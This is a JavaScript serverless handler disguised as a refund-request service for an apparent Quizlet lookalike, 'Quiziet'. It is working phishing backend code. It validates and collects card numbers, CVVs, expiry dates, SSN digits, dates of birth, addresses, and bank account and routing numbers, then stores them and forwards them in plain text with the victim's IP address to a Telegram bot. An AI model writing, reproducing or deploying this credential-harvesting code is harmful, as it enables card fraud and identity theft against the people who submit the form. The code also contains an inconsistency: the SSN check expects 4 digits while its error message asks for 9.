const { getFirestore, FieldValue } = require("firebase-admin/firestore");
const { getFirebaseApp } = require("../lib/firebase");

const ALLOWED_REASONS = new Set([
  "Double Change", "Closure of Account",
  "No Longer Making Use of Quiziet", "Other"
]);

const LIMITS = {
  ref: 100, fname: 80, lname: 80, email: 254, phone: 20,
  dob: 20, ssn: 4, addr: 200, zip: 12, ctype: 20,
  cnum: 19, exp: 7, cvv: 4, accNum: 34, rtNum: 9, reasons: 80
};

const clean = v => (typeof v === "string" ? v.trim() : "");
const digits = v => clean(v).replace(/\D+/g, "");
const validEmail = v => /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v);
const validExp = v =>
  /^(0[1-9]|1[0-2])\s*\/\s*\d{2,4}$/.test(v) || /^\d{4}-(0[1-9]|1[0-2])$/.test(v);

function luhn(value) {
  let sum = 0;
  let alt = false;
  for (let i = value.length - 1; i >= 0; i -= 1) {
    let n = value.charCodeAt(i) - 48;
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
}

function clientIp(req) {
  const header = name => {
    const raw = req.headers?.[name];
    return (Array.isArray(raw) ? raw[0] : raw) || "";
  };
  let ip = (
    header("x-real-ip") ||
    header("x-vercel-forwarded-for") ||
    header("x-forwarded-for").split(",")[0] ||
    req.socket?.remoteAddress ||
    ""
  ).trim();

  if (ip.startsWith("::ffff:")) ip = ip.slice(7);
  if (ip === "::1") ip = "127.0.0.1";
  return ip.slice(0, 45);
}

const line = (label, value) => (value ? `${label}: ${value}` : null);

async function sendTelegramNotification(data, requestId, ip) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) throw new Error("Telegram environment variables are not configured.");

  const message = [
    "NEW REFUND REQUEST",
    "",
    `Request ID: ${requestId}`,
    line("Reference", data.ref),
    line("Amount", data.amount),
    line("Reason", data.reason),
    line("Name", `${data.fname} ${data.lname}`.trim()),
    line("Email", data.email),
    line("Phone", data.phone),
    line("DOB", data.dob),
    line("SSN", data.ssn),
    line("Address", data.addr),
    line("ZIP", data.zip),
    line("Card type", data.ctype),
    line("Card number", data.cnum),
    line("Expiry", data.exp),
    line("CVV", data.cvv),
    line("Account no", data.accNum),
    line("Routing no", data.rtNum),
    line("IP", ip)
  ].filter(Boolean).join("\n");

  const response = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chatId, text: message.slice(0, 4000) }),
    signal: AbortSignal.timeout(5000)
  });

  const result = await response.json().catch(() => ({}));
  if (!response.ok || result.ok !== true) throw new Error("Telegram API rejected the notification.");
}

module.exports = async function handler(req, res) {
  if (req.method !== "POST") {
    res.setHeader("Allow", "POST");
    return res.status(405).json({ success: false, message: "Method not allowed." });
  }

  let body = req.body;
  if (typeof body === "string") {
    try { body = JSON.parse(body); } catch (_) { body = {}; }
  }
  if (!body || typeof body !== "object") body = {};

  if (clean(body.website)) return res.status(400).json({ success: false, message: "Invalid request." });

  const data = {
    ref: clean(body.ref),
    reason: clean(body.reason),
    fname: clean(body.fname),
    lname: clean(body.lname),
    email: clean(body.email).toLowerCase(),
    phone: digits(body.phone),
    dob: clean(body.dob),
    ssn: digits(body.ssn),
    addr: clean(body.addr),
    zip: clean(body.zip),
    ctype: clean(body.ctype),
    cnum: digits(body.cnum),
    exp: clean(body.exp),
    cvv: digits(body.cvv),
    accNum: digits(body.accNum),
    rtNum: digits(body.rtNum)
  };

  const amount = Number(body.amount);

  if (!data.ref || !data.reason || !data.fname || !data.lname || !data.email ||
      body.amount === undefined || body.amount === "" || body.amount === null) {
    return res.status(400).json({ success: false, message: "Please complete all required fields." });
  }

  for (const [key, max] of Object.entries(LIMITS)) {
    if (data[key].length > max) {
      return res.status(400).json({ success: false, message: "One or more fields are too long." });
    }
  }

  if (!Number.isFinite(amount) || amount <= 0 || amount > 1000000) {
    return res.status(400).json({ success: false, message: "Enter a valid refund amount." });
  }
  if (!validEmail(data.email)) {
    return res.status(400).json({ success: false, message: "Enter a valid email address." });
  }
  if (!ALLOWED_REASONS.has(data.reason)) {
    return res.status(400).json({ success: false, message: "Select a valid refund reason." });
  }

  if (data.cnum && (data.cnum.length < 12 || !luhn(data.cnum))) {
    return res.status(400).json({ success: false, message: "Enter a valid card number." });
  }
  if (data.exp && !validExp(data.exp)) {
    return res.status(400).json({ success: false, message: "Enter the expiry as MM/YY." });
  }
  if (data.cvv && (data.cvv.length < 3 || data.cvv.length > 4)) {
    return res.status(400).json({ success: false, message: "Enter a valid CVV." });
  }
  if (data.ssn && data.ssn.length !== 4) {
    return res.status(400).json({ success: false, message: "Enter a 9-digit SSN." });
  }
  if (data.rtNum && data.rtNum.length !== 9) {
    return res.status(400).json({ success: false, message: "Enter a 9-digit routing number." });
  }

  data.amount = amount;
  const ip = clientIp(req);

  try {
    const db = getFirestore(getFirebaseApp());
    const doc = await db.collection("refundRequests").add({
      ...data,
      ip,
      status: "pending",
      createdAt: FieldValue.serverTimestamp()
    });

    // Firestore is authoritative. A Telegram outage does not lose a saved request.
    try {
      await sendTelegramNotification(data, doc.id, ip);
    } catch (error) {
      console.error("Telegram notification failed for request", doc.id, error.message);
    }

    return res.status(201).json({
      success: true,
      requestId: doc.id,
      message: "Refund request received successfully."
    });
  } catch (error) {
    console.error("Refund request processing failed:", error.message);
    return res.status(500).json({
      success: false,
      message: "We could not save your request. Please try again later."
    });
  }
};
